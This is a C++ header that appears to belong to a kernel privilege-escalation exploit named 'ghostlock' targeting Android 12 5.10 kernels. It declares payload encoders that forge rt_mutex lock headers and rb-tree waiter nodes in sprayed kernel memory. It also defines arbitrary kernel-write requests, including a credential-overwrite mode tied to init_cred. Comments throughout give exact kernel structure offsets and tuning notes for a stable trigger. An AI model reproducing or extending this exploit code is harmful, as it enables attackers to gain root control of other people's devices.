#ifndef PAYLOAD_BUILDER_H
#define PAYLOAD_BUILDER_H

#include <cstddef>
#include <cstdint>


#include <cstddef>
#include <cstdint>
#include <span>
#include <type_traits>

namespace ghostlock::memory {
    /* Immutable description of one kernel write. `preserve_child` selects the
 * one-child erase layout; false selects the leaf/zero layout. */
    enum class WriteMode : int32_t {
        Disabled = 0,
        Zero = 1,
        Credential = 2,
    };

    struct WriteRequest final {
        std::uintptr_t target = 0;
        WriteMode mode = WriteMode::Disabled;
        bool preserve_child = false;

        [[nodiscard]] static constexpr WriteRequest make(std::uintptr_t target,
                                                         WriteMode mode,
                                                         bool leaf) noexcept {
            return WriteRequest{target, mode, !leaf};
        }
    };

    struct PayloadWriteLayout final {
        std::uintptr_t parent = 0;
        std::uintptr_t right = 0;
        std::uintptr_t left = 0;
        std::uintptr_t fops = 0;
        bool needs_credential_copy = false;
    };

    static_assert(std::is_standard_layout_v<WriteRequest>);
    static_assert(std::is_trivially_copyable_v<WriteRequest>);
    static_assert(offsetof(WriteRequest, target) == 0);
    static_assert(offsetof(WriteRequest, mode) == sizeof(std::uintptr_t));
    static_assert(std::is_standard_layout_v<PayloadWriteLayout>);
    static_assert(std::is_trivially_copyable_v<PayloadWriteLayout>);

    /* Fixed payload fragment sizes shared by the encoders and their callers. */
    inline constexpr std::size_t kCompactWaiterBytes = 0x30;

    /* Bounds-checked encoders. They return false without modifying memory when
 * the destination cannot contain every field required by the layout. */
    [[nodiscard]] bool encode_compact_waiter(
        std::span<std::byte> waiter, const WriteRequest &request,
        const PayloadWriteLayout &layout) noexcept;

    [[nodiscard]] bool encode_multicast_waiter(
        std::span<std::byte> buffer, std::size_t waiter_offset,
        std::size_t task_offset, std::size_t lock_offset, std::uintptr_t fake_task,
        std::uintptr_t fake_lock) noexcept;

    /* pass6.5 (DIAGNOSIS10 §2-3): walk-safe fake rt_mutex header and planted
     * waiter node, encoded from the VERIFIED android12-5.10 semantics:
     * struct rt_mutex { wait_lock +0x00, waiters.rb_node +0x08,
     * rb_leftmost +0x10, owner +0x18 } (non-debug); struct rt_mutex_waiter
     * { tree_entry +0x00, pi_tree_entry +0x18, task +0x30, lock +0x38,
     * prio +0x40, deadline +0x48 }; RB_RED=0/RB_BLACK=1; the single-node
     * root encoding is NULL|RB_BLACK = 1 (rb_link_node parent-raw then
     * __rb_insert's root case), NOT a parent pointer. */
    inline constexpr std::size_t kRtMutexHeaderBytes = 0x20;
    inline constexpr std::size_t kRtMutexWaiterNodeBytes = 0x50;

    struct RtMutexHeaderSpec final {
        std::uintptr_t waiter_node = 0; /* kernel VA of the planted node */
        std::uintptr_t owner = 0;       /* 0: the verified [9] clean exit */
    };

    struct RtMutexWaiterSpec final {
        std::uintptr_t node_va = 0; /* this node's kernel VA */
        std::uintptr_t lock = 0;     /* its fake lock VA (BUG_ON(w->lock==lock)) */
        std::uintptr_t task = 0;    /* wake target (init_task => no-op) */
        uint32_t prio = 0;          /* == deposit prio => insert right => no wake */
    };

    /* pass6.7 (DIAGNOSIS12 §4): the sentinel node's prio. The real walk
     * mutates the requeued waiter's prio to task->prio (rtmutex.c:681) BEFORE
     * rt_mutex_enqueue (rtmutex.c:684) sorts it into the tree; with the
     * sentinel at 140 the trigger's prio (121..139) sorts LEFT and
     * rb_insert_color_cached (rbtree.h:135-140) installs the KERNEL-STACK
     * node as rb_leftmost - every later rt_mutex_top_waiter
     * (rtmutex_common.h:53-62) then follows a dangling stack pointer once the
     * pselect frame dies (the minidump #12 BUG_ON class). A sentinel prio
     * below EVERY sched_setattr result (and below every task->prio incl. SCHED_
     * DEADLINE's -1, whose deadline=0 tiebreak also sorts right) makes every
     * requeue insert RIGHT, so rb_leftmost never leaves the sentinel. */
    inline constexpr std::uint32_t kRtMutexSentinelPrio = 0xFFFFFFFFu;

    /* +0x00 wait_lock=0 (qspinlock unlocked: __ARCH_SPIN_LOCK_UNLOCKED
     * .val = 0), +0x08 rb_root.rb_node = waiter_node (the sentinel anchor),
     * +0x10 rb_leftmost = 0 (pass6.7: the empty cache - rt_mutex_top_waiter
     * returns NULL with zero derefs and the requeue inserts right, so the
     * field never moves), +0x18 owner. */
    [[nodiscard]] bool build_rt_mutex_header(
        std::span<std::byte> header, const RtMutexHeaderSpec &spec) noexcept;

    /* tree_entry = single-node root {1, 0, 0}; pi_tree_entry RB_CLEAR_NODE'd
     * (self-parent => any dequeue_pi early-returns); task/lock/prio/deadline. */
    [[nodiscard]] bool build_rt_mutex_waiter_node(
        std::span<std::byte> node, const RtMutexWaiterSpec &spec) noexcept;

    /* pass6.6 (DIAGNOSIS11 §3): canary magic for the UNOWNED plant fields.
     * Non-canonical (bits 63:48 != 0xffff) and outside every user VA range,
     * so a walk consuming one faults at the value itself:
     *     fault_addr & 0xFFFF == the page-relative offset of the field.
     * Unique per field by construction. Static plant data - never part of
     * any guard comparison set. */
    [[nodiscard]] inline std::uint64_t rt_mutex_canary(
            std::uintptr_t page_off) noexcept {
        return 0xCA66000000000000ULL |
               (static_cast<std::uint64_t>(page_off) & 0xFFFFULL);
    }

    /* One payload chunk is one ORDER3 image (0x8000); the buffer carries two
     * identical copies and kernel_off = (buf_off + delta) mod chunk. */
    inline constexpr std::size_t kRtMutexChunkMask = 0x7FFF;

    /* Plant-area page offsets (the canary surface skips them: their contents
     * are the per-slot plants, verified window by window). Mirrors
     * attack::kSprayLockAreaBase/kRtMutexNodeAreaBase with the 64-slot
     * rotation extents; the plant test asserts they agree. */
    inline constexpr std::uintptr_t kRtMutexSlotAreaLo = 0x2000;
    inline constexpr std::uintptr_t kRtMutexSlotAreaHi = 0x3000;
    inline constexpr std::uintptr_t kRtMutexNodeAreaLo = 0x3A00;
    inline constexpr std::uintptr_t kRtMutexNodeAreaHi = 0x4E00;

    /* The full plant description consumed by both the planter and the
     * verifier (single source of truth). */
    struct RtMutexPlantSpec final {
        std::uintptr_t page_base = 0;   /* sprayed chunk base (kernel VA) */
        std::uintptr_t lock_va = 0;     /* header location (slot or legacy) */
        std::uintptr_t node_va = 0;     /* per-slot node; 0 = legacy (the node
                                         * is the separately stamped W0) */
        std::uintptr_t header_node = 0; /* what the header points at */
        std::uintptr_t task_va = 0;
        std::uint32_t prio = 0;
        long long payload_delta = 0;    /* kernel = (buf + delta) mod chunk */
    };

    /* Fill every unowned 8-byte word of one chunk with canary(offset)
     * (DIAGNOSIS11 §2.4 exclusions: the byte-untouched VALUE node homes and
     * both layouts' stamp ranges). The planter's stamps and plant write
     * AFTER this fill and win over any overlap. */
    void fill_plant_canaries(std::span<std::byte> chunk,
                             long long payload_delta) noexcept;

    /* Write the walk-safe header (0x20) + its canary tail (0x20) and, when
     * spec.node_va is set, the planted node (0x50) into one chunk. */
    [[nodiscard]] bool plant_rt_mutex(
            std::span<std::byte> chunk, const RtMutexPlantSpec &spec) noexcept;

    struct RtMutexPlantCheck final {
        std::size_t off;      /* chunk-relative offset of the first mismatch */
        const char *field;    /* lock_header | waiter_node | canary */
        bool ok;
    };

    /* pass6.7 (DIAGNOSIS12 §6): the PLANT_RECYCLED divergence inventory.
     * On a failed check, enumerate EVERY divergent 8-byte word across the
     * lock header window, the node window and the canary surface (field +
     * chunk-relative offset + want/got) so one trace distinguishes H1
     * (foreign page content: scattered words, values no plant can produce)
     * from H2 (a planter-vs-verifier disagreement: one systematic word).
     * Returns the number of divergences found (capped by `cap`). */
    struct RtMutexPlantDiff {
        const char *field;
        std::size_t off;
        std::uint64_t want;
        std::uint64_t got;
    };

    [[nodiscard]] std::size_t rt_mutex_plant_diffs(
            std::span<const std::byte> chunk, const RtMutexPlantSpec &spec,
            RtMutexPlantDiff *out, std::size_t cap) noexcept;

    /* Verify the plant image at trigger time: the lock header window, the
     * planted node and the whole canary surface. */
    [[nodiscard]] RtMutexPlantCheck check_rt_mutex_plant(
            std::span<const std::byte> chunk,
            const RtMutexPlantSpec &spec) noexcept;

    /* pass6.8 (DIAGNOSIS13 §3): read the planted rb_leftmost word (lock header
     * +0x10) from one chunk - the on-device substitute for the kernel-read we
     * do not have. Returns the word and sets *valid=false when the lock window
     * falls outside the chunk. The pass6.7 empty-cache contract is
     * rb_leftmost == 0; a non-zero value on a canary-OK page is the
     * dangle/foreign signal to catch BEFORE the walk. */
    [[nodiscard]] std::uint64_t rt_mutex_plant_rb_leftmost(
            std::span<const std::byte> chunk, const RtMutexPlantSpec &spec,
            bool *valid) noexcept;

    /* pass6.9 (DIAGNOSIS14): the planter's kernel-VA -> chunk-relative buffer
     * offset mapping, exposed so the walk-replay pre-fire gate can read a
     * planted word (the lock header / sentinel node) at its buffer offset from
     * the deposit page. `kernel_va` is the word's kernel VA, `page_base` the
     * sprayed chunk base, `payload_delta` the active kernel=(buf+delta) shift. */
    [[nodiscard]] std::size_t rt_mutex_plant_buf_off(
            std::uintptr_t kernel_va, std::uintptr_t page_base,
            long long payload_delta) noexcept;
} // namespace ghostlock::memory

namespace ghostlock::memory {
    /* Resolve the request-dependent words shared by the three route encoders. */
    PayloadWriteLayout payload_write_layout(
        const WriteRequest *request, uintptr_t page_base,
        uintptr_t default_fops, uintptr_t credential_fops,
        uintptr_t init_cred_alias);

    /* Encode the route-neutral compact waiter write arm. Value writes always use
 * {pc=value,right=0,left=target}; leaf writes use {pc=target-8,0,0}. */
    void build_compact_waiter_payload(
        unsigned char *waiter, const WriteRequest *request,
        const PayloadWriteLayout *layout);

    int32_t payload_write_layout_matches_request(
        const WriteRequest *request, const PayloadWriteLayout *layout);

    int32_t payload_write_layout_accepts_page(
        const WriteRequest *request, const PayloadWriteLayout *layout);

    void build_multicast_waiter_payload(
        unsigned char *buffer, size_t waiter_offset, size_t task_offset,
        size_t lock_offset, uintptr_t fake_task, uintptr_t fake_lock);

    /* Fixed request/layout vectors, including the upstream unified compact arm. */
    int32_t payload_builder_fixed_vector_test(void);
} // namespace ghostlock::memory

#endif
